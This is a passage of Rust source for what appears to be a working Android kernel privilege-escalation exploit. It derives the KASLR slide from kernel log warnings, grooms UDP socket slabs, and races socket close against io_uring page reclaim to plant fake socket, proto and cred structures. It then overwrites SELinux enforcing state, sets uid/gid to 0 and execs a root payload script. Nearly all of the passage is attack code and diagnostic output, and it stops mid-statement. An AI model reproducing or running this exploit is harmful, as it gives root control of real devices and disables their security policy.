    let rg = unsafe { syscall(SYS_SETRESGID, 0i64, 0i64, 0i64) } as i32;
    let rg_err = if rg < 0 { errno() } else { 0 };
    let ru = unsafe { syscall(SYS_SETRESUID, 0i64, 0i64, 0i64) } as i32;
    let ru_err = if ru < 0 { errno() } else { 0 };
    let uid2 = unsafe { syscall(SYS_GETUID) } as i32;
    let euid2 = unsafe { syscall(SYS_GETEUID) } as i32;
    let gid2 = unsafe { syscall(SYS_GETGID) } as i32;
    let egid2 = unsafe { syscall(SYS_GETEGID) } as i32;

    sh.root_setres_rg.store(rg, Ordering::Relaxed);
    sh.root_setres_errg.store(rg_err, Ordering::Relaxed);
    sh.root_setres_ru.store(ru, Ordering::Relaxed);
    sh.root_setres_erru.store(ru_err, Ordering::Relaxed);
    sh.root_uid_after.store(uid2 as i64, Ordering::Relaxed);
    sh.root_euid_after.store(euid2 as i64, Ordering::Relaxed);
    sh.root_gid_after.store(gid2 as i64, Ordering::Relaxed);
    sh.root_egid_after.store(egid2 as i64, Ordering::Relaxed);

    // Replace this whole process with /system/bin/sh running the Cranberry
    // payload bridge (which prints identity/caps/SELinux, runs session.sh and
    // prints SESSION_RC/DONE). The io_uring fds are not CLOEXEC, so the matched
    // stage-1 held block (fake cred/proto/table) stays allocated across exec.
    let path = b"/system/bin/sh\0";
    let arg0 = b"/system/bin/sh\0";
    let arg1 = b"/data/local/tmp/cranberry_payload.sh\0";
    let env1 = b"PATH=/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:/system_ext/bin:/system/bin:/system/xbin:/odm/bin:/vendor/bin:/vendor/xbin:/data/local/tmp\0";
    let env2 = b"HOME=/data/local/tmp\0";
    let env3 = b"ANDROID_ROOT=/system\0";
    let env4 = b"ANDROID_DATA=/data\0";
    let env5 = b"TMPDIR=/data/local/tmp\0";
    let argv: [*const u8; 3] = [arg0.as_ptr(), arg1.as_ptr(), std::ptr::null()];
    let envp: [*const u8; 6] = [
        env1.as_ptr(), env2.as_ptr(), env3.as_ptr(), env4.as_ptr(), env5.as_ptr(), std::ptr::null(),
    ];
    let ret = unsafe {
        syscall(SYS_EXECVE,
            path.as_ptr() as *const c_void,
            argv.as_ptr(),
            envp.as_ptr()) as i32
    };
    let exec_err = if ret < 0 { errno() } else { 0 };
    sh.root_exec_ret.store(ret, Ordering::Relaxed);
    sh.root_exec_errno.store(exec_err, Ordering::Relaxed);
    sh.root_done.store(true, Ordering::Release);
}

fn now_ns() -> u64 {
    cyc_to_ns(rd_cycles())
}

fn rel_ns(v: i64, t: i64) -> i64 {
    if v == 0 { return -999999; }
    let d = v - t;
    if d >= 0 { cyc_to_ns(d as u64) as i64 } else { -(cyc_to_ns((-d) as u64) as i64) }
}

fn elapsed_ms(start: u64) -> u64 {
    cyc_to_ns(rd_cycles().saturating_sub(start)) / 1_000_000
}

fn median_i64(v: &[i64]) -> i64 {
    let mut s = v.to_vec();
    s.sort_unstable();
    s[s.len() / 2]
}

fn main() {
    let start_cyc = rd_cycles();
    let args: Vec<String> = std::env::args().collect();
    let max_attempts: usize = args.get(1).and_then(|s| s.parse().ok()).unwrap_or(20);
    let d_ns: i64 = args.get(2).and_then(|s| s.parse().ok()).unwrap_or(400);
    let stagger_ns: i64 = args.get(3).and_then(|s| s.parse().ok()).unwrap_or(100);
    let tclose_ns: i64 = args.get(4).and_then(|s| s.parse().ok()).unwrap_or(30000);
    let calls: usize = args.get(5).and_then(|s| s.parse().ok()).unwrap_or(100);
    let lead1_ns: i64 = args.get(6).and_then(|s| s.parse().ok()).unwrap_or(20000);
    let lead2_ns: i64 = args.get(7).and_then(|s| s.parse().ok()).unwrap_or(5000);
    let extra_ns: i64 = args.get(8).and_then(|s| s.parse().ok()).unwrap_or(50000);
    let slabs: usize = args.get(9).and_then(|s| s.parse().ok()).unwrap_or(128);
    let first_t: usize = args.get(10).and_then(|s| s.parse().ok()).unwrap_or(1);
    let target_override = parse_opt_addr(args.get(11));
    let callback_override = parse_opt_addr(args.get(12));
    let mode: u64 = args.get(13).and_then(|s| s.parse().ok()).unwrap_or(1);
    let warm: u64 = args.get(14).and_then(|s| s.parse().ok()).unwrap_or(0);
    let rounds: usize = args.get(15).and_then(|s| s.parse().ok()).unwrap_or(8);
    let adapt: u64 = args.get(16).and_then(|s| s.parse().ok()).unwrap_or(1);
    let adapt_win: usize = args.get(17).and_then(|s| s.parse().ok()).unwrap_or(5);
    let explicit_slide = args.get(18).and_then(|s| parse_hex_u64(s)).filter(|v| *v != 0);

    let boot_id = rd_boot_id();
    println!("BOOT_ID actual={} valid={} elapsed_ms={}", boot_id, valid_boot_id(&boot_id), elapsed_ms(start_cyc));
    if !valid_boot_id(&boot_id) {
        println!("ABORT could not read a valid live boot id from /proc/sys/kernel/random/boot_id");
        return;
    }

    let log_slide = match parse_kslide_from_logcat() {
        Ok(Some(x28)) => {
            let s = x28.wrapping_sub(STATIC_CTYPE);
            let ok = validate_slide(s);
            println!("KASLR_LOGCAT x28={:#x} static_ctype={:#x} slide={:#x} valid={}", x28, STATIC_CTYPE, s, ok.is_some());
            ok
        }
        Ok(None) => {
            println!("KASLR_LOGCAT no matching process_preds+0x6c8 cve98276_filter WARN found");
            None
        }
        Err(e) => {
            println!("KASLR_LOGCAT_ERR errno={}", e);
            None
        }
    };
    let (slide, kaslr_source) = match (explicit_slide, log_slide) {
        (Some(s), Some(l)) => {
            if validate_slide(s).is_none() || s != l {
                println!("ABORT explicit slide {:#x} disagrees with logcat slide {:#x}", s, l);
                return;
            }
            (s, "explicit+logcat")
        }
        (Some(s), None) => match validate_slide(s) {
            Some(v) => (v, "explicit"),
            None => {
                println!("ABORT explicit slide {:#x} is invalid", s);
                return;
            }
        },
        (None, Some(l)) => (l, "logcat"),
        (None, None) => {
            println!("ABORT no valid cve98276_filterprobe2 WARN x28 in kernel log and no explicit slide");
            return;
        }
    };
    let target = target_override.unwrap_or_else(|| STATIC_TARGET.wrapping_add(slide));
    let callback = callback_override.unwrap_or_else(|| STATIC_CALLBACK_LEAK.wrapping_add(slide));
    let cb_unhash = STATIC_CALLBACK_UNHASH.wrapping_add(slide);
    let zero_page = STATIC_ZERO_PAGE.wrapping_add(slide);
    let init_net = STATIC_INIT_NET.wrapping_add(slide);
    let selinux_state = STATIC_SELINUX_STATE.wrapping_add(slide);
    let root_user = STATIC_ROOT_USER.wrapping_add(slide);
    let init_groups = STATIC_INIT_GROUPS.wrapping_add(slide);
    let init_user_ns = STATIC_INIT_USER_NS.wrapping_add(slide);
    if selinux_state < 0xffff_ffc0_0000_0000
        || root_user < 0xffff_ffc0_0000_0000
        || init_groups < 0xffff_ffc0_0000_0000
        || init_user_ns < 0xffff_ffc0_0000_0000
        || init_net < 0xffff_ffc0_0000_0000
        || cb_unhash < 0xffff_ffc0_0000_0000
    {
        println!("ABORT derived live addresses are outside the kernel image range (slide={:#x})", slide);
        return;
    }
    println!("KASLR slide={:#x} source={} target={:#x} callback_stage1={:#x} callback_unhash={:#x} zero_page={:#x} init_net={:#x} selinux_state={:#x} root_user={:#x} init_groups={:#x} init_user_ns={:#x} elapsed_ms={}",
        slide, kaslr_source, target, callback, cb_unhash, zero_page, init_net, selinux_state, root_user, init_groups, init_user_ns, elapsed_ms(start_cyc));

    println!("RECLAIM start max_attempts={} D_ns={} stagger_ns={} Tclose_ns={} calls={} lead1_ns={} lead2_ns={} extra_ns={} slabs={} first_t={} target={:#x} callback={:#x} mode={} warm={} rounds={} adapt={} adapt_win={} cntfrq={} enforce_before={} boot_id={} elapsed_ms={}",
        max_attempts, d_ns, stagger_ns, tclose_ns, calls, lead1_ns, lead2_ns, extra_ns,
        slabs, first_t, target, callback, mode, warm, rounds, adapt, adapt_win, cntfrq(), read_enforce(), boot_id, elapsed_ms(start_cyc));

    if slabs < 16 {
        println!("ABORT slabs too small");
        return;
    }

    pin(0);

    // Keep the net timestamp static key enabled across attempts.
    let keep = new_udp();
    if keep >= 0 {
        let a = addr_loopback(0);
        let _ = unsafe { bind(keep, &a, mem::size_of::<SockAddrIn>() as u32) };
        let mut ts = Timespec { tv_sec: 0, tv_nsec: 0 };
        let _ = unsafe { ioctl(keep, SIOCGSTAMPNS_NEW, &mut ts) };
    }

    let send_sock = new_udp();
    if send_sock < 0 {
        println!("send_sock create failed errno={}", errno());
        return;
    }

    let sh = Arc::new(Shared {
        epoch: AtomicU64::new(0),
        send_epoch: AtomicU64::new(0),
        fd: AtomicI32::new(-1),
        targets: [const { AtomicI64::new(0) }; 6],
        enter: [const { AtomicI64::new(0) }; 6],
        exit: [const { AtomicI64::new(0) }; 6],
        res: [const { AtomicI32::new(-999) }; 6],
        err: [const { AtomicI32::new(0) }; 6],
        done1: AtomicU32::new(0),
        send_sock: AtomicI32::new(send_sock),
        send_target: AtomicI64::new(0),
        send_port: AtomicU16::new(PORT),
        send_marker: AtomicU64::new(0),
        send_enter: AtomicI64::new(0),
        send_exit: AtomicI64::new(0),
        res_send: AtomicI32::new(-999),
        done2: AtomicU32::new(0),
        stop: AtomicBool::new(false),
        state: [const { AtomicU32::new(0) }; 6],
        worker_tid: AtomicU32::new(0),
        stage2_armed: AtomicBool::new(false),
        root_flag: AtomicBool::new(false),
        root_done: AtomicBool::new(false),
        root_setres_rg: AtomicI32::new(-999),
        root_setres_errg: AtomicI32::new(0),
        root_setres_ru: AtomicI32::new(-999),
        root_setres_erru: AtomicI32::new(0),
        root_uid_after: AtomicI64::new(-1),
        root_euid_after: AtomicI64::new(-1),
        root_uid_before: AtomicI64::new(-1),
        root_euid_before: AtomicI64::new(-1),
        root_gid_before: AtomicI64::new(-1),
        root_egid_before: AtomicI64::new(-1),
        root_gid_after: AtomicI64::new(-1),
        root_egid_after: AtomicI64::new(-1),
        root_tid: AtomicU32::new(0),
        root_exec_ret: AtomicI32::new(-999),
        root_exec_errno: AtomicI32::new(0),
    });

    // ---- Groom UDP slabs on CPU0 (multi-round) ----
    let n = slabs * SLAB_OBJS;
    let mut handles = Vec::new();

    // Held mappings/fds are intentionally kept alive to preserve the fake-sock pages.
    let mut held: Vec<(i32, *mut u8, *mut u8)> = Vec::new();
    let mut attempts_done = 0usize;
    let mut bind_errs = 0usize;
    let mut attach_errs = 0usize;
    let mut uring_errs = 0usize;
    let mut total_mismatch_attempts = 0usize;
    let mut stage = 1u32;
    let mut task_ptr = 0u64;
    let mut att_global = 0usize;
    let mut d_hist: Vec<i64> = Vec::new();
    let mut first_round = true;
    let mut rounds_done = 0usize;
    let mut stage2_block_user: *mut u8 = std::ptr::null_mut();
    let mut stage2_block_va = 0u64;
    let mut stage2_prep_tmpl = [0u8; OBJ_SIZE];
    let mut stage2_final_tmpl = [0u8; OBJ_SIZE];
    // 0 = prep callback pending, 1 = final callback pending, 2 = final fired.
    let mut stage2_phase = 0u8;

    'rounds: for round in 0..rounds.max(1) {
        if att_global >= max_attempts { break; }
        rounds_done = round + 1;

        let g0 = rd_cycles();
        let mut batch: Vec<i32> = Vec::with_capacity(n);
        let mut alloc_fail = 0usize;
        for _ in 0..n {
            let fd = new_udp();
            if fd < 0 { alloc_fail += 1; }
            batch.push(fd);
        }
        let g1 = rd_cycles();
        // Free all non-kept sockets in allocation order; keep i % 26 == 0.
        for i in 0..n {
            if i % SLAB_OBJS != 0 {
                if batch[i] >= 0 {
                    unsafe { close(batch[i]); }
                }
            }
        }
        let g2 = rd_cycles();
        println!("GROOM round={} slabs={} objs={} alloc_fail={} std_alloc_us={} std_free_us={} keep_fds={} d_hist={:?} elapsed_ms={}",
            round, slabs, n, alloc_fail, cyc_to_ns(g1 - g0) / 1000, cyc_to_ns(g2 - g1) / 1000, slabs, d_hist, elapsed_ms(start_cyc));

        if first_round {
            for cpu in 1..=4 {
                let s = sh.clone();
                handles.push(thread::spawn(move || worker_simple(s, cpu)));
            }
            {
                let s = sh.clone();
                handles.push(thread::spawn(move || worker_cpu5(s)));
            }
            thread::sleep(std::time::Duration::from_millis(5));
            println!("THREADS_READY elapsed_ms={}", elapsed_ms(start_cyc));
            first_round = false;
        }

        let mut t = first_t;
        let max_t = slabs.saturating_sub(3);
        let mut round_att = 0usize;

        while att_global < max_attempts && t <= max_t {
            let att = att_global;
            att_global += 1;
            round_att += 1;
            let tmpl = if stage == 1 {
                build_fake_sock(target, callback, mode, zero_page)
            } else if stage2_phase == 0 {
                stage2_prep_tmpl
            } else {
                stage2_final_tmpl
            };
            let idx = t * SLAB_OBJS;
            let fd = batch[idx];
            batch[idx] = -1;
            if fd < 0 {
                t += 1;
                continue;
            }
            attempts_done += 1;
            let d_eff_ns = if adapt != 0 {
                if d_hist.is_empty() { d_ns } else { median_i64(&d_hist) }
            } else {
                d_ns
            };
            if warm & 1 != 0 {
                let one: u32 = 1;
                let wr = unsafe { setsockopt(fd, SOL_SOCKET, 9, &one as *const u32 as *const c_void, 4) };
                if attempts_done <= 2 {
                    println!("WARM1 att={} fd={} wr={} errno={}", att, fd, wr, if wr < 0 { errno() } else { 0 });
                }
            }

            // Phase 1: bind on CPU1, ioctl on CPUs 2..5.
            let now = rd_cycles() as i64;
            let tbase = now + ns_to_cyc(lead1_ns);
            sh.fd.store(fd, Ordering::Relaxed);
            sh.targets[1].store(tbase, Ordering::Relaxed);
            for k in 0..4usize {
                sh.targets[2 + k].store(tbase + ns_to_cyc(d_eff_ns + (k as i64) * stagger_ns), Ordering::Relaxed);
            }
            sh.done1.store(0, Ordering::Relaxed);
            sh.epoch.fetch_add(1, Ordering::Release);
            if warm & 2 != 0 {
                let one: u32 = 1;
                let wr = unsafe { setsockopt(fd, SOL_SOCKET, 9, &one as *const u32 as *const c_void, 4) };
                if attempts_done <= 2 {
                    println!("WARM2 att={} fd={} wr={} errno={}", att, fd, wr, if wr < 0 { errno() } else { 0 });
                }
            }
            if !wait_phase1(&sh, tbase + ns_to_cyc(1_000_000)) {
                let d1 = sh.done1.load(Ordering::Acquire);
                println!("TIMEOUT phase1 att={} t={} done1={:#x} now-tbase_ns={}", att, t, d1,
                    cyc_to_ns((rd_cycles() as i64 - tbase).unsigned_abs()));
                for cpu in 1..=5 {
                    if d1 & (1u32 << cpu) == 0 {
                        let ent = sh.enter[cpu].load(Ordering::Relaxed);
                        let ext = sh.exit[cpu].load(Ordering::Relaxed);
                        println!("  MISS cpu={} state={} ent_rel_ns={} ext_rel_ns={} res={} err={}",
                            cpu, sh.state[cpu].load(Ordering::Relaxed),
                            if ent != 0 { cyc_to_ns((ent - sh.targets[cpu].load(Ordering::Relaxed)).unsigned_abs()) as i64 } else { -1 },
                            if ext != 0 { cyc_to_ns((ext - sh.targets[cpu].load(Ordering::Relaxed)).unsigned_abs()) as i64 } else { -1 },
                            sh.res[cpu].load(Ordering::Relaxed), sh.err[cpu].load(Ordering::Relaxed));
                    }
                }
                unsafe { close(fd); }
                t += 1;
                continue;
            }
            if adapt != 0 {
                let l1_a = rel_ns(sh.enter[1].load(Ordering::Relaxed), sh.targets[1].load(Ordering::Relaxed));
                let bdur_a = cyc_to_ns(sh.exit[1].load(Ordering::Relaxed).saturating_sub(sh.enter[1].load(Ordering::Relaxed)) as u64) as i64;
                if l1_a >= 0 && l1_a <= 2000 && bdur_a > 100 && bdur_a <= 60000 {
                    let mut cands: Vec<i64> = Vec::new();
                    for k in 0..4usize {
                        let cpu = 2 + k;
                        let lk = rel_ns(sh.enter[cpu].load(Ordering::Relaxed), sh.targets[cpu].load(Ordering::Relaxed));
                        if lk < 0 || lk > 2000 { continue; }
                        let idur = cyc_to_ns(sh.exit[cpu].load(Ordering::Relaxed).saturating_sub(sh.enter[cpu].load(Ordering::Relaxed)) as u64) as i64;
                        if idur <= 100 || idur > 60000 { continue; }
                        cands.push(bdur_a - idur + l1_a - lk - (k as i64) * stagger_ns);
                    }
                    if !cands.is_empty() {
                        cands.sort_unstable();
                        let sample = cands[cands.len() / 2];
                        d_hist.push(sample);
                        if d_hist.len() > adapt_win.max(1) {
                            d_hist.remove(0);
                        }
                    }
                }
            }
            let r_bind = sh.res[1].load(Ordering::Relaxed);
            let e_bind = sh.err[1].load(Ordering::Relaxed);
            if r_bind != 0 {
                bind_errs += 1;
                if bind_errs <= 5 {
                    println!("bind_err att={} t={} errno={} r_bind={}", att, t, e_bind, r_bind);
                }
                unsafe { close(fd); }
                t += 1;
                continue;
            }
            let t_attach0 = rd_cycles();
            if let Err(e) = attach_nlattr(fd, calls) {
                attach_errs += 1;
                println!("ABORT attach failed att={} t={} calls={} errno={} {:?}", att, t, calls, e.raw_os_error().unwrap_or(0), e);
                unsafe { close(fd); }
                break 'rounds;
            }
            let t_attach1 = rd_cycles();
            let attach_ns = cyc_to_ns(t_attach1 - t_attach0);

            // Phase 2: sender CPU5 sends to PORT; close A during the BPF stall, then
            // immediately reclaim A's freed order-3 slab page with a fresh io_uring.
            let want_marker = marker_for(att as u64);
            sh.send_marker.store(want_marker, Ordering::Relaxed);
            let now2 = rd_cycles() as i64;
            let send_target = now2 + ns_to_cyc(lead2_ns);
            let close_target = send_target + ns_to_cyc(tclose_ns);
            sh.send_port.store(PORT, Ordering::Relaxed);
            sh.send_target.store(send_target, Ordering::Relaxed);
            sh.done2.store(0, Ordering::Relaxed);
            if stage == 2 && stage2_phase == 1 {
                // Fresh final layout and reset secondary hslot count=1/lock=0
                // before every final attempt. No callback is in flight here:
                // the previous attempt's send and callback already returned.
                switch_fake_table_final(
                    stage2_block_user,
                    selinux_state,
                    stage2_block_va + (FAKE_HS2_FINAL_OFF as u64),
                );
            }
            sh.send_epoch.fetch_add(1, Ordering::Release);
            spin_until(close_target);

            let close_t0 = rd_cycles();
            unsafe { close(fd); }
            let close_t1 = rd_cycles();

            let setup_t0 = rd_cycles();
            let (ufd, _params) = setup_uring(512);
            if ufd >= 0 {
                // Clear FD_CLOEXEC (F_SETFD=2, FD_CLOEXEC=1) so the held
                // io_uring file survives execve into the payload. The matched
                // stage-1 block holds the fake cred/proto/table.
                unsafe { fcntl(ufd, 2, 0); }
            }
            let setup_t1 = rd_cycles();
            let mut rings: *mut u8 = std::ptr::null_mut();
            let mut sqes: *mut u8 = std::ptr::null_mut();
            let mut mmap_t1 = setup_t1;
            if ufd >= 0 {
                rings = make_map(ufd, IORING_OFF_SQ_RING, MAP_LEN);
                if !rings.is_null() {
                    fill_slots(rings, MAP_LEN, &tmpl);
                }
                sqes = make_map(ufd, IORING_OFF_SQES, MAP_LEN);
                if !sqes.is_null() {
                    fill_slots(sqes, MAP_LEN, &tmpl);
                }
                mmap_t1 = rd_cycles();
            }
            let fill_t1 = rd_cycles();

            let p2ok = wait_phase2(&sh, rd_cycles() as i64 + ns_to_cyc(10_000_000));
            if p2ok {
                spin_until((rd_cycles() as i64) + ns_to_cyc(extra_ns));
            }
            let send_ns = {
                let se = sh.send_exit.load(Ordering::Relaxed);
                let ss = sh.send_enter.load(Ordering::Relaxed);
                if se > ss { cyc_to_ns((se - ss) as u64) } else { 0 }
            };
            let send_rs = sh.res_send.load(Ordering::Relaxed);

            let mut mismatches: Vec<Mismatch> = Vec::new();
            if ufd >= 0 && !rings.is_null() && !sqes.is_null() {
                std::sync::atomic::fence(std::sync::atomic::Ordering::SeqCst);
                scan_map(rings, &tmpl, 0, &mut mismatches);
                scan_map(sqes, &tmpl, 1, &mut mismatches);
                if mismatches.is_empty() {
                    unsafe { munmap(rings as *mut c_void, MAP_LEN); munmap(sqes as *mut c_void, MAP_LEN); close(ufd); }
                } else {
                    held.push((ufd, rings, sqes));
                }
            } else {
                uring_errs += 1;
            }

            let reclaim_ns = cyc_to_ns(fill_t1 - close_t0);
            let close_ns = cyc_to_ns(close_t1 - close_t0);
            let setup_ns = if ufd >= 0 { cyc_to_ns(setup_t1 - setup_t0) } else { 0 };
            let mmap_ns = if ufd >= 0 { cyc_to_ns(mmap_t1 - setup_t1) } else { 0 };
            let fill_ns = if ufd >= 0 && !rings.is_null() && !sqes.is_null() { cyc_to_ns(fill_t1 - mmap_t1) } else { 0 };
            let enforce_now = read_enforce();

            let l1 = rel_ns(sh.enter[1].load(Ordering::Relaxed), sh.targets[1].load(Ordering::Relaxed));
            let l2 = rel_ns(sh.enter[2].load(Ordering::Relaxed), sh.targets[2].load(Ordering::Relaxed));
            let l3 = rel_ns(sh.enter[3].load(Ordering::Relaxed), sh.targets[3].load(Ordering::Relaxed));
            let l4 = rel_ns(sh.enter[4].load(Ordering::Relaxed), sh.targets[4].load(Ordering::Relaxed));
            let l5 = rel_ns(sh.enter[5].load(Ordering::Relaxed), sh.targets[5].load(Ordering::Relaxed));
            println!("ATT att={} t={} bind_ok=1 bind_ns={} attach_us={} close_ns={} setup_ns={} mmap_ns={} fill_ns={} reclaim_us={} send_us={} send_rs={} p2ok={} ufd={} mism={} enforce={} l=[{},{},{},{},{}] d_eff={} s2phase={}",
                att, t,
                cyc_to_ns(sh.exit[1].load(Ordering::Relaxed).saturating_sub(sh.enter[1].load(Ordering::Relaxed)) as u64),
                attach_ns / 1000, close_ns, setup_ns, mmap_ns, fill_ns, reclaim_ns / 1000,
                send_ns / 1000, send_rs, p2ok, ufd, mismatches.len(), enforce_now, l1, l2, l3, l4, l5, d_eff_ns, stage2_phase);

            if !mismatches.is_empty() {
                total_mismatch_attempts += 1;
                for m in mismatches.iter().take(40) {
                    let slot = m.off / OBJ_SIZE;
                    let field = m.off % OBJ_SIZE;
                    println!("MISMATCH map={} off={:#x} slot={} field={:#x} got={:#x} exp={:#x}",
                        if m.map_id == 0 { "rings" } else { "sqes" }, m.off, slot, field, m.got, m.exp);
                }
                if stage == 1 {
                    let (hit_map, hit_slot) = match mismatch_slot_and_map(&mismatches) {
                        Some(v) => v,
                        None => {
                            println!("STAGE1_LAYOUT_INVALID att={} t={} mism={} (mismatches span multiple maps/slots)", att, t, mismatches.len());
                            break 'rounds;
                        }
                    };
                    let pid = std::process::id();
                    let mut tid = sh.worker_tid.load(Ordering::Acquire);
                    for _ in 0..1000 {
                        if tid != 0 { break; }
                        thread::sleep(std::time::Duration::from_millis(1));
                        tid = sh.worker_tid.load(Ordering::Acquire);
                    }
                    println!("STAGE1_HIT att={} t={} enforce={} mism={} pid={} worker_tid={} hit_map={} hit_slot={} elapsed_ms={}",
                        att, t, enforce_now, mismatches.len(), pid, tid,
                        if hit_map == 0 { "rings" } else { "sqes" }, hit_slot, elapsed_ms(start_cyc));
                    let mut parsed: Option<(u64, u64, u64)> = None;
                    let mut parse_err: i32 = 0;
                    let parse_start = rd_cycles();
                    let mut parse_tries = 0u32;
                    for _try in 0..100 {
                        parse_tries += 1;
                        match parse_warn_for_pid(tid) {
                            Ok(Some(v)) => { parsed = Some(v); break; }
                            Ok(None) => {}
                            Err(e) => { parse_err = e; }
                        }
                        thread::sleep(std::time::Duration::from_millis(20));
                    }
                    println!("STAGE1_PARSE pid={} worker_tid={} tries={} parse_us={} found={} elapsed_ms={}", pid, tid, parse_tries, cyc_to_ns(rd_cycles().saturating_sub(parse_start)) / 1000, parsed.is_some(), elapsed_ms(start_cyc));
                    match parsed {
                        Some((x21, x22, x19)) if x21 == x22 && valid_task_ptr(x21) && valid_direct_ptr(x19) => {
                            // The WARN x19 is the stale fake sock pointer
                            // (block_va + slot*0x4c0). Recover the order-3 block
                            // base and require 32 KiB alignment before writing
                            // the fake proto/table/cred tail at block_va+0x7b80.
                            let slot_span = (hit_slot as u64).checked_mul(OBJ_SIZE as u64);
                            let block_va_opt = slot_span.and_then(|sp| x19.checked_sub(sp));
                            let block_va_ok = match (block_va_opt, slot_span) {
                                (Some(b), Some(sp)) => {
                                    valid_direct_ptr(b)
                                        && (b & (MAP_LEN as u64 - 1)) == 0
                                        && x19 == b.wrapping_add(sp)
                                }
                                _ => false,
                            };
                            let boot_after = rd_boot_id();
                            if !block_va_ok || boot_after != boot_id {
                                println!("STAGE1_LEAK_INVALID pid={} worker_tid={} x21={:#x} x22={:#x} x19={:#x} slot={} block_va={:#x} block_ok={} boot_same={}",
                                    pid, tid, x21, x22, x19, hit_slot, block_va_opt.unwrap_or(0), block_va_ok, boot_after == boot_id);
                                break 'rounds;
                            }
                            let block_va = block_va_opt.unwrap();
                            let block_user = if hit_map == 0 { rings } else { sqes };
                            let fake_proto_va = block_va + (FAKE_PROTO_OFF as u64);
                            let fake_table_va = block_va + (FAKE_TABLE_OFF as u64);
                            let hs1_prep_va = block_va + (FAKE_HS1_PREP_OFF as u64);
                            let hs2_prep_va = block_va + (FAKE_HS2_PREP_OFF as u64);
                            let hs2_final_va = block_va + (FAKE_HS2_FINAL_OFF as u64);
                            let fake_tsec_va = block_va + (FAKE_TSEC_OFF as u64);
                            let fake_cred_va = block_va + (FAKE_CRED_OFF as u64);
                            init_tail(
                                block_user,
                                fake_proto_va,
                                fake_table_va,
                                hs1_prep_va,
                                hs2_prep_va,
                                hs2_final_va,
                                fake_tsec_va,
                                fake_cred_va,
                                root_user,
                                init_user_ns,
                                init_groups,
                            );
                            let ctx = Stage2Ctx { callback: cb_unhash, fake_proto: fake_proto_va, init_net, target };
                            stage2_prep_tmpl = build_fake_sock_stage2_prep(&ctx, selinux_state);
                            stage2_final_tmpl = build_fake_sock_stage2_final(&ctx, x21, fake_cred_va);
                            stage2_block_user = block_user;
                            stage2_block_va = block_va;
                            stage2_phase = 0;
                            task_ptr = x21;
                            stage = 2;
                            sh.stage2_armed.store(true, Ordering::Release);
                            println!("STAGE1_LEAK pid={} worker_tid={} task={:#x} x22={:#x} fake_sk={:#x} valid=1 raw_err={} slot={} block_va={:#x} block_user={:#x} fake_cred={:#x} elapsed_ms={}",
                                pid, tid, x21, x22, x19, parse_err, hit_slot, block_va, block_user as u64, fake_cred_va, elapsed_ms(start_cyc));
                            println!("STAGE2_ARMED att={} next_t={} callback={:#x} fake_proto={:#x} fake_table={:#x} fake_cred={:#x} table_prep=({:#x},{:#x}) mask=0 enforce={} elapsed_ms={}",
                                att, t + 1, cb_unhash, fake_proto_va, fake_table_va, fake_cred_va, hs1_prep_va, hs2_prep_va, read_enforce(), elapsed_ms(start_cyc));
                            t += 1;
                            continue;
                        }
                        Some((x21, x22, x19)) => {
                            println!("STAGE1_LEAK_INVALID pid={} worker_tid={} x21={:#x} x22={:#x} x19={:#x} valid_task={} valid_direct={} raw_err={}",
                                pid, tid, x21, x22, x19, valid_task_ptr(x21), valid_direct_ptr(x19), parse_err);
                            break 'rounds;
                        }
                        None => {
                            println!("STAGE1_LEAK_MISSING pid={} worker_tid={} raw_err={}", pid, tid, parse_err);
                            break 'rounds;
                        }
                    }
                } else {
                    let (hit_map, hit_slot) = match mismatch_slot_and_map(&mismatches) {
                        Some(v) => v,
                        None => {
                            println!("STAGE2_LAYOUT_INVALID att={} t={} phase={} mism={} (mismatches span multiple maps/slots)",
                                att, t, stage2_phase, mismatches.len());
                            break 'rounds;
                        }
                    };
                    let map_name = if hit_map == 0 { "rings" } else { "sqes" };
                    // udp_lib_unhash clears skc_node.pprev@0x70 (and in the
                    // final template skc_portaddr_node.pprev@0x20) after the
                    // hlist unlinks. The receive path alone only touches
                    // 0xd8/0xe0/0xe8/0x100/0x108, so a cleared 0x70 is proof
                    // the unlink callback executed in this attempt's page.
                    let cb70 = has_field_cleared(&mismatches, 0x70);
                    let cb20 = has_field_cleared(&mismatches, 0x20);
                    if stage2_phase == 0 {
                        if cb70 {
                            println!("STAGE2_PREP_HIT att={} t={} slot={} map={} cb70=1 cb20={} enforce={} mism={} elapsed_ms={}",
                                att, t, hit_slot, map_name, cb20, read_enforce(), mismatches.len(), elapsed_ms(start_cyc));
                            let hs2_final_va = stage2_block_va + (FAKE_HS2_FINAL_OFF as u64);
                            switch_fake_table_final(stage2_block_user, selinux_state, hs2_final_va);
                            stage2_phase = 1;
                            println!("STAGE2_FINAL_ARMED att={} next_t={} enforce={} table_hash={:#x} table_hash2={:#x} mask=0 hs2_count=1 hs2_lock=0 elapsed_ms={}",
                                att, t + 1, read_enforce(), selinux_state.wrapping_sub(8), hs2_final_va, elapsed_ms(start_cyc));
                        } else {
                            println!("STAGE2_PREP_CANDIDATE att={} t={} slot={} map={} cb70=0 enforce={} mism={} elapsed_ms={} (unlink did not run; retrying prep)",
                                att, t, hit_slot, map_name, read_enforce(), mismatches.len(), elapsed_ms(start_cyc));
                        }
                        t += 1;
                        continue;
                    } else if stage2_phase == 1 {
                        if cb70 {
                            // Final callback ran. The primary count at
                            // selinux_state+0 was already decremented once
                            // (0x01010001 -> 0x01010000). Never issue another
                            // final callback: a second decrement would turn
                            // the enforcing byte 0x00 into 0xff.
                            stage2_phase = 2;
                            println!("STAGE2_FINAL_HIT att={} t={} slot={} map={} cb70=1 cb20={} task={:#x} enforce={} mism={} root_flag={} root_done={} elapsed_ms={}",
                                att, t, hit_slot, map_name, cb20, task_ptr, read_enforce(), mismatches.len(),
                                sh.root_flag.load(Ordering::Acquire), sh.root_done.load(Ordering::Acquire), elapsed_ms(start_cyc));
                            let deadline = rd_cycles() as i64 + ns_to_cyc(500_000_000);
                            while !sh.root_done.load(Ordering::Acquire) && (rd_cycles() as i64) < deadline {
                                thread::sleep(std::time::Duration::from_millis(1));
                            }
                            println!("ROOT_RESULT att={} t={} root_flag={} root_done={} root_tid={} uid_before={} euid_before={} gid_before={} egid_before={} setresgid_ret={} setresgid_errno={} setresuid_ret={} setresuid_errno={} uid_after={} euid_after={} gid_after={} egid_after={} exec_ret={} exec_errno={} enforce={} boot_same={} elapsed_ms={}",
                                att, t,
                                sh.root_flag.load(Ordering::Acquire), sh.root_done.load(Ordering::Acquire),
                                sh.root_tid.load(Ordering::Relaxed),
                                sh.root_uid_before.load(Ordering::Relaxed), sh.root_euid_before.load(Ordering::Relaxed),
                                sh.root_gid_before.load(Ordering::Relaxed), sh.root_egid_before.load(Ordering::Relaxed),
